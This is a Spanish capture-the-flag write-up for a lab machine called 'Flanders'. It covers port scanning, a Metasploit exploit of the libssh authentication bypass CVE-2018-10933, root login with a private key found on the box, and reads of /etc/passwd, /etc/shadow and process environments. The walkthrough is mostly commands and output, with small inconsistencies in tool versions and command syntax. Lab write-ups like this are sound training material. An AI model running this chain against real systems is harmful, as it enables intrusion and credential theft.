# Flanders — CTF Writeup

**IP objetivo:** `10.0.100.34` **Dificultad:** Media **Flags encontradas:** 4

---

## Índice

1. [Reconocimiento — Escaneo de puertos](https://claude.ai/chat/6f51474e-b130-4974-877c-211050035acb#1-reconocimiento--escaneo-de-puertos)
2. [Identificación de versión del servicio](https://claude.ai/chat/6f51474e-b130-4974-877c-211050035acb#2-identificaci%C3%B3n-de-versi%C3%B3n-del-servicio)
3. [Búsqueda de vulnerabilidad](https://claude.ai/chat/6f51474e-b130-4974-877c-211050035acb#3-b%C3%BAsqueda-de-vulnerabilidad)
4. [Explotación con Metasploit](https://claude.ai/chat/6f51474e-b130-4974-877c-211050035acb#4-explotaci%C3%B3n-con-metasploit)
5. [Post-explotación — Flag 1](https://claude.ai/chat/6f51474e-b130-4974-877c-211050035acb#5-post-explotaci%C3%B3n--flag-1)
6. [Escalada de privilegios](https://claude.ai/chat/6f51474e-b130-4974-877c-211050035acb#6-escalada-de-privilegios)
7. [Acceso root vía SSH — Flag 2](https://claude.ai/chat/6f51474e-b130-4974-877c-211050035acb#7-acceso-root-v%C3%ADa-ssh--flag-2)
8. [Flag 3 — /etc/shadow](https://claude.ai/chat/6f51474e-b130-4974-877c-211050035acb#8-flag-3--etcshadow)
9. [Flag 4 — Variables de entorno](https://claude.ai/chat/6f51474e-b130-4974-877c-211050035acb#9-flag-4--variables-de-entorno)
10. [Resumen de flags](https://claude.ai/chat/6f51474e-b130-4974-877c-211050035acb#-resumen-de-flags)

---

## 1. Reconocimiento — Escaneo de puertos

Primero hacemos un escaneo de puertos hacia la IP de la máquina.

```bash
sudo nmap -T5 -sS -p- 10.0.100.34
```

**Output:**

```text
Starting Nmap 7.91 ( https://nmap.org ) at 2021-02-17 08:38 EST
Nmap scan report for 10.0.100.34
Host is up (0.068s latency).
Not shown: 65534 closed ports
PORT     STATE SERVICE
6022/tcp open  x11
```

Encontramos un único puerto abierto: **6022/tcp**.

---

## 2. Identificación de versión del servicio

Ahora identificamos qué servicio y versión corre exactamente en ese puerto.

```bash
sudo nmap -sV -p -T5 6022 10.0.100.34
```

**Output:**

```text
Starting Nmap 7.991 ( https://nmap.org ) at 2026-09-23 15:39 -0600
Nmap scan report for 10.0.100.34
Host is up (0.25s latency).

PORT     STATE SERVICE VERSION
6022/tcp open  ssh     libssh 0.8.1 (protocol 2.0)
```

El servicio es **libssh 0.8.1**, no OpenSSH — dato clave para la siguiente fase.

---

## 3. Búsqueda de vulnerabilidad

Investigando la versión de libssh encontramos su CVE correspondiente:

> ### [CVE-2018-10933](https://ine.com/blog/libssh-auth-bypass-cve-2018-10933)
> 
> **Auth Bypass en libssh** — permite autenticarse como servidor sin credenciales válidas, aprovechando un fallo en la máquina de estados del protocolo de autenticación.

---

## 4. Explotación con Metasploit

Usamos `msfconsole` para explotar la vulnerabilidad.

```bash
msfconsole -q
```

**Buscamos el módulo correspondiente a libssh:**

```text
msf > search libssh

Matching Modules
================

   #  Full Name                                 Disclosure Date  Rank    Check  Name
   -  ---------                                 ---------------  ----    -----  ----
   0  auxiliary/scanner/ssh/libssh_auth_bypass  2018-10-16       normal  No     libssh Authentication Bypass Scanner
   1    \_ action: Execute                      .                .       .      Execute a command
   2    \_ action: Shell                        .                .       .      Spawn a shell
```

**Cargamos el módulo y revisamos sus opciones:**

```text
msf > use auxiliary/scanner/ssh/libssh_auth_bypass
msf auxiliary(scanner/ssh/libssh_auth_bypass) > options

Module options (auxiliary/scanner/ssh/libssh_auth_bypass):

   Name           Current Setting  Required  Description
   ----           ---------------  --------  -----------
   CHECK_BANNER   true             no        Check banner for libssh
   CMD                             no        Command or alternative shell
   CreateSession  true             no        Create a new session for every successful login
   RHOSTS                          yes       The target host(s)
   RPORT          22               yes       The target port
   SPAWN_PTY      false            no        Spawn a PTY
   THREADS        1                yes       The number of concurrent threads (max one per host)

Auxiliary action:

   Name   Description
   ----   -----------
   Shell  Spawn a shell
```

**Configuramos `RHOST`, `RPORT` y `SPAWN_PTY`, y ejecutamos:**

```text
msf auxiliary(scanner/ssh/libssh_auth_bypass) > set RHOST 10.0.100.34
RHOST => 10.0.100.34
msf auxiliary(scanner/ssh/libssh_auth_bypass) > set RPORT 6022
RPORT => 6022
msf auxiliary(scanner/ssh/libssh_auth_bypass) > set SPAWN_PTY true
SPAWN_PTY => true
msf auxiliary(scanner/ssh/libssh_auth_bypass) > exploit

[*] 10.0.100.34:6022 - Attempting authentication bypass
[*] Attempting "Shell" Action, see "show actions" for more details
[*] Command shell session 3 opened (10.10.5.38:36725 -> 10.0.100.34:6022) at 2026-09-23 16:32:08 -0600
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

**Confirmamos la sesión activa e interactuamos con ella:**

```text
msf auxiliary(scanner/ssh/libssh_auth_bypass) > sessions

Active sessions
===============

  Id  Name  Type   Information                                      Connection
  --  ----  ----   -----------                                      ----------
  3         shell  libssh Authentication Bypass Scanner (SSH-2.0-libssh_0.8.1)  10.10.5.38:36725 -> 10.0.100.34:6022

msf auxiliary(scanner/ssh/libssh_auth_bypass) > sessions -i 3
[*] Starting interaction with 3...

$
```

Estamos dentro del sistema.

---

## 5. Post-explotación — Flag 1

Exploramos el directorio actual:

```bash
$ ls -la
```

```text
total 24
drwxr-xr-x 1 ETSCTF www-data 4096 Nov 11  2019 .
drwxr-xr-x 1 root   root     4096 Nov 11  2019 ..
-rw-r--r-- 1 ETSCTF www-data  220 May 15  2017 .bash_logout
-rw-r--r-- 1 ETSCTF www-data 3526 May 15  2017 .bashrc
-rw-r--r-- 1 ETSCTF www-data  675 May 15  2017 .profile
drwxr-xr-x 2 ETSCTF root     4096 Nov 11  2019 .ssh
```

No hay flag aquí, así que subimos de directorio hasta llegar a `/etc`, donde encontramos un archivo interesante:

```bash
$ cat /etc/passwd
```

```text
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/bin/false
sshd:x:101:65534::/run/sshd:/usr/sbin/nologin
messagebus:x:102:102::/var/run/dbus:/bin/false
systemd-timesync:x:103:104:systemd Time Synchronization,,,:/run/systemd:/bin/false
systemd-network:x:104:105:systemd Network Management,,,:/run/systemd/netif:/bin/false
systemd-resolve:x:105:106:systemd Resolver,,,:/run/systemd/resolve:/bin/false
systemd-bus-proxy:x:106:107:systemd Bus Proxy,,,:/run/systemd:/bin/false
Debian-exim:x:107:108::/var/spool/exim4:/bin/false
ETSCTF:x:1000:33:ETSCTF_3c01828ae9d09a381f4dcc205899c41e:/home/ETSCTF:/bin/bash
```

**Flag 1:** `ETSCTF_3c01828ae9d09a381f4dcc205899c41e` 📂 _Ruta:_ `/etc/passwd` (campo GECOS del usuario `ETSCTF`)

---

## 6. Escalada de privilegios

Revisamos los procesos y puertos activos en el sistema:

```bash
$ ps aux
```

```text
USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root           1  0.0  0.0  17956  2700 pts/0    Ss+  21:21   0:00 /bin/bash /en...
root          20  0.0  0.0  69964  3000 ?        Ss   21:21   0:00 /usr/sbin/ssh...
root          38  0.0  0.0  51256  2708 pts/0    S+   21:21   0:00 runuser -l ET...
ETSCTF        39  0.0  0.0  20556  2676 ?        SLs  21:21   0:00 /usr/src/buil...
ETSCTF      1791  0.0  0.0  20556  2552 ?        S    22:19   0:00 /usr/src/buil...
ETSCTF      2092  0.0  0.0  20556  2552 ?        S    22:29   0:00 /usr/src/buil...
ETSCTF      3133  0.0  0.0  29892  3408 ?        R    23:02   0:00 /usr/src/buil...
ETSCTF      3134  0.0  0.0   4284   744 pts/1    Ss   23:02   0:00 sh -l
ETSCTF      3272  0.0  0.0  36640  2728 pts/1    R+   23:06   0:00 ps aux
```

```bash
$ ss -tulnp
```

```text
Netid  State      Recv-Q Send-Q Local Address:Port     Peer Address:Port
udp    UNCONN     0      0      127.0.0.11:41649        *:*
tcp    LISTEN     0      128    127.0.0.1:22             *:*
tcp    LISTEN     0      10        *:6022                *:*   users:(("ssh_server_fork",pid=39,fd=3))
tcp    LISTEN     0      4096   127.0.0.11:46357          *:*
```

Hay **otro servidor SSH corriendo como root** en `127.0.0.1:22`. Vamos a `.ssh` para revisar si hay una llave privada utilizable:

```bash
$ cd .ssh
$ ls -la
```

```text
total 24
drwxr-xr-x 1 ETSCTF root     4096 Sep 23 23:20 .
drwxr-xr-x 1 ETSCTF www-data 4096 Nov 11  2019 ..
-rw-r--r-- 1 ETSCTF www-data  222 Sep 23 23:20 known_hosts
-rw------- 1 ETSCTF root     1766 Nov 11  2019 mykey
-rw-r--r-- 1 ETSCTF root      399 Nov 11  2019 mykey.pub
```

---

## 7. Acceso root vía SSH — Flag 2

Nos conectamos como root usando la llave privada `mykey`:

```bash
$ ssh root@127.0.0.1 -i mykey
```

```text
Enter passphrase for key 'mykey': OkilyDokily

Linux flanders.echocity-f.com 6.1.0-50-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.1.176-1 (2026-07-02) x86_64
root@flanders:~#
```

La passphrase se dedujo de la temática del reto (referencia a Ned Flanders — su frase característica): **`OkilyDokily`**

Con acceso root, listamos el directorio home:

```bash
root@flanders:~# ls
```

```text
ETSCTF_52c54a395c329657c8b0b653c5fecd6d
```

**Flag 2:** `ETSCTF_52c54a395c329657c8b0b653c5fecd6d` 📂 _Ruta:_ `/root/ETSCTF_52c54a395c329657c8b0b653c5fecd6d`

---

## 8. Flag 3 — /etc/shadow

Antes no teníamos permisos para leer `/etc/shadow`. Ahora, como root, sí:

```bash
root@flanders:/etc# cat shadow
```

```text
root:*:18183:0:99999:7:::
daemon:*:18183:0:99999:7:::
bin:*:18183:0:99999:7:::
sys:*:18183:0:99999:7:::
sync:*:18183:0:99999:7:::
games:*:18183:0:99999:7:::
man:*:18183:0:99999:7:::
lp:*:18183:0:99999:7:::
mail:*:18183:0:99999:7:::
news:*:18183:0:99999:7:::
uucp:*:18183:0:99999:7:::
proxy:*:18183:0:99999:7:::
www-data:*:18183:0:99999:7:::
backup:*:18183:0:99999:7:::
list:*:18183:0:99999:7:::
irc:*:18183:0:99999:7:::
gnats:*:18183:0:99999:7:::
nobody:*:18183:0:99999:7:::
_apt:*:18183:0:99999:7:::
sshd:*:18211:0:99999:7:::
messagebus:*:18211:0:99999:7:::
systemd-timesync:*:18211:0:99999:7:::
systemd-network:*:18211:0:99999:7:::
systemd-resolve:*:18211:0:99999:7:::
systemd-bus-proxy:*:18211:0:99999:7:::
Debian-exim:!:18211:0:99999:7:::
ETSCTF:ETSCTF_47f4c4969160730bc95c15df6ce1563d:18211:0:99999:7:::
```

 **Flag 3:** `ETSCTF_47f4c4969160730bc95c15df6ce1563d` 📂 _Ruta:_ `/etc/shadow` (campo de hash de contraseña del usuario `ETSCTF`)

---

## 9. Flag 4 — Variables de entorno

Por último, buscamos la flag restante inspeccionando las variables de entorno de todos los procesos activos:

```bash
root@flanders:~# strings /proc/*/environ | grep ETSCTF
```

```text
strings: /proc/1791/environ: Permission denied
strings: /proc/2092/environ: Permission denied
strings: /proc/3133/environ: Permission denied
strings: /proc/3134/environ: Permission denied
strings: /proc/3454/environ: Permission denied
strings: /proc/3471/environ: Permission denied
strings: /proc/3472/environ: Permission denied
strings: /proc/3779/environ: Permission denied
strings: /proc/39/environ: Permission denied
ETSCTF_FLAG=ETSCTF_af95062a3c690efeb2acdcd8b6b84cab
ETSCTF_FLAG=ETSCTF_af95062a3c690efeb2acdcd8b6b84cab
```

 **Flag 4:** `ETSCTF_af95062a3c690efeb2acdcd8b6b84cab` 📂 _Ruta:_ variable de entorno `ETSCTF_FLAG` de un proceso en ejecución (`/proc/*/environ`)

---

## Resumen de flags

| #   | Flag                                      | Ubicación                                |
| --- | ----------------------------------------- | ---------------------------------------- |
| 1   | `ETSCTF_3c01828ae9d09a381f4dcc205899c41e` | `/etc/passwd`                            |
| 2   | `ETSCTF_52c54a395c329657c8b0b653c5fecd6d` | `/root/ETSCTF_*`                         |
| 3   | `ETSCTF_47f4c4969160730bc95c15df6ce1563d` | `/etc/shadow`                            |
| 4   | `ETSCTF_af95062a3c690efeb2acdcd8b6b84cab` | `strings /proc/*/environ \| grep ETSCTF` |

---

## Resumen técnico

|Fase|Herramienta|Hallazgo clave|
|---|---|---|
|Escaneo|`nmap`|Puerto 6022 abierto|
|Enumeración|`nmap -sV`|libssh 0.8.1|
|Vulnerabilidad|Búsqueda CVE|CVE-2018-10933 (Auth Bypass)|
|Explotación|Metasploit (`libssh_auth_bypass`)|Shell sin credenciales|
|Escalada|Llave SSH interna (`mykey`)|Acceso root vía loopback|